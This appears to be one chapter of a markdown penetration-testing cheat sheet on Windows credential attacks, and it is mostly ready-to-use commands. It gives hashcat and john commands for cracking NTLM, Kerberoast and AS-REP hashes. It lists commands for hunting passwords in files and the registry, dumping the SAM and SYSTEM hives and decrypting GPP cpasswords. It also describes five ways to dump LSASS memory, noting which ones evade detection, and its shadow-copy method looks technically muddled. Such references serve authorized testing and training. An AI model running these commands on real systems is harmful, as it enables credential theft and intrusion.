[◀ Prev: Active Directory Attacks](12-active-directory-attacks.md) · [🏠 Index](README.md) · [Next: Lateral Movement & Pivoting ▶](14-lateral-movement.md)

---

# 13 · Credential Attacks & Hash Cracking

## 13.1 Windows Hash Types

| Hash Type | Format / Length | Hashcat Mode | John Format |
| --- | --- | --- | --- |
| NTLM (NT hash) | 32 hex chars | -m 1000 | --format=NT |
| NTLMv1 (Net-NTLMv1) | Username::Domain:challenge:response | -m 5500 | --format=netntlm |
| NTLMv2 (Net-NTLMv2) | User::Domain:challenge:hmac | -m 5600 | --format=netntlmv2 |
| Kerberoast (TGS) | $krb5tgs$23$*...* | -m 13100 | --format=krb5tgs |
| AS-REP (krb5asrep) | $krb5asrep$23$user@domain:... | -m 18200 | --format=krb5asrep |
| MSCACHE / DCC2 | $DCC2$10240#username#hash | -m 2100 | --format=mscash2 |
| MS-CHAP v2 | challenge:response | -m 14800 | --format=mschapv2 |
| LMNT (legacy) | LM:NT combined | -m 3000 | --format=LM |

```bash
# Identify hash type
hashid 'HASH_VALUE'
name-that-hash -t 'HASH_VALUE'

# hashcat commands
hashcat -m 1000 ntlm.hash            /usr/share/wordlists/rockyou.txt
hashcat -m 5600 ntlmv2.hash          /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.hash           /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.hash          /usr/share/wordlists/rockyou.txt
hashcat -m 1000 ntlm.hash            rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# john commands
john ntlm.hash   --format=NT       --wordlist=rockyou.txt
john ntlmv2.hash --format=netntlmv2 --wordlist=rockyou.txt
john kerb.hash   --format=krb5tgs --wordlist=rockyou.txt
john kerb.hash   --format=krb5tgs --rules=All --wordlist=rockyou.txt
```

## 13.2 Credential Hunting on Windows (Post-Shell)

```bash
# ── FILE SYSTEM ──────────────────────────────────────────────────────
# Search for passwords in all text files
findstr /si password C:\*.txt C:\*.xml C:\*.ini C:\*.conf 2>$null
Get-ChildItem -Path C:\ -Include *.txt,*.xml,*.ini,*.conf -Recurse 2>$null | \
  Select-String -Pattern 'password|passwd|cred|secret' | Select Path,LineNumber,Line

# Unattend.xml — Windows deployment credentials
Get-ChildItem C:\ -Filter unattend.xml -Recurse 2>$null
Get-ChildItem C:\Windows\Panther -Recurse 2>$null
Get-ChildItem C:\Windows\System32\Sysprep 2>$null
# Credentials encoded as base64 in AdministratorPassword field

# SAM + SYSTEM hive (offline extraction)
reg save HKLM\SAM C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
# From Kali: impacket-secretsdump -sam SAM -system SYSTEM LOCAL

# PowerShell history
Get-Content (Get-PSReadlineOption).HistorySavePath
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# ── REGISTRY ──────────────────────────────────────────────────────────
reg query HKLM /f password /t REG_SZ /s
reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
reg query 'HKCU\SOFTWARE\SimonTatham\PuTTY\Sessions' /s
reg query 'HKCU\SOFTWARE\OpenSSH\Agent\Keys'

# ── CREDENTIAL MANAGER ────────────────────────────────────────────────
cmdkey /list
vaultcmd /listcreds:'Windows Credentials' /all
vaultcmd /listcreds:'Web Credentials' /all

# ── GPP PASSWORDS ─────────────────────────────────────────────────────
# Group Policy Preferences credentials in SYSVOL
crackmapexec smb $TARGET -u user -p pass -M gpp_password
# Manual: search SYSVOL for Groups.xml, Services.xml, Scheduledtasks.xml
findstr /S /I cpassword \\domain.local\SYSVOL\domain.local\Policies\*.xml
# Decrypt cpassword:
gpp-decrypt 'ENCRYPTED_VALUE'
```

## 13.3 LSASS Dump Techniques

```bash
# Method 1: Task Manager (interactive session needed)
# Task Manager -> Details -> lsass.exe -> Right click -> Create Dump File

# Method 2: ProcDump (needs Sysinternals — may trigger Defender)
.\procdump.exe -ma lsass.exe C:\Temp\lsass.dmp

# Method 3: comsvcs.dll (built-in Windows DLL — less detected)
$lsassPID = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump $lsassPID C:\Temp\lsass.dmp full

# Method 4: createdump.exe (Windows 10+)
cd 'C:\Program Files\dotnet'
.\createdump.exe -u -f C:\Temp\lsass.dmp (Get-Process lsass).Id

# Method 5: Volume Shadow Copy (stealthy)
# vssadmin create shadow /for=C:
# copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\lsass.exe
lsass_copy.exe

# Parse dump offline on Kali
# pypykatz lsa minidump C:\Temp\lsass.dmp
# mimikatz: sekurlsa::minidump lsass.dmp -> sekurlsa::logonpasswords
```

---

[◀ Prev: Active Directory Attacks](12-active-directory-attacks.md) · [🏠 Index](README.md) · [Next: Lateral Movement & Pivoting ▶](14-lateral-movement.md)
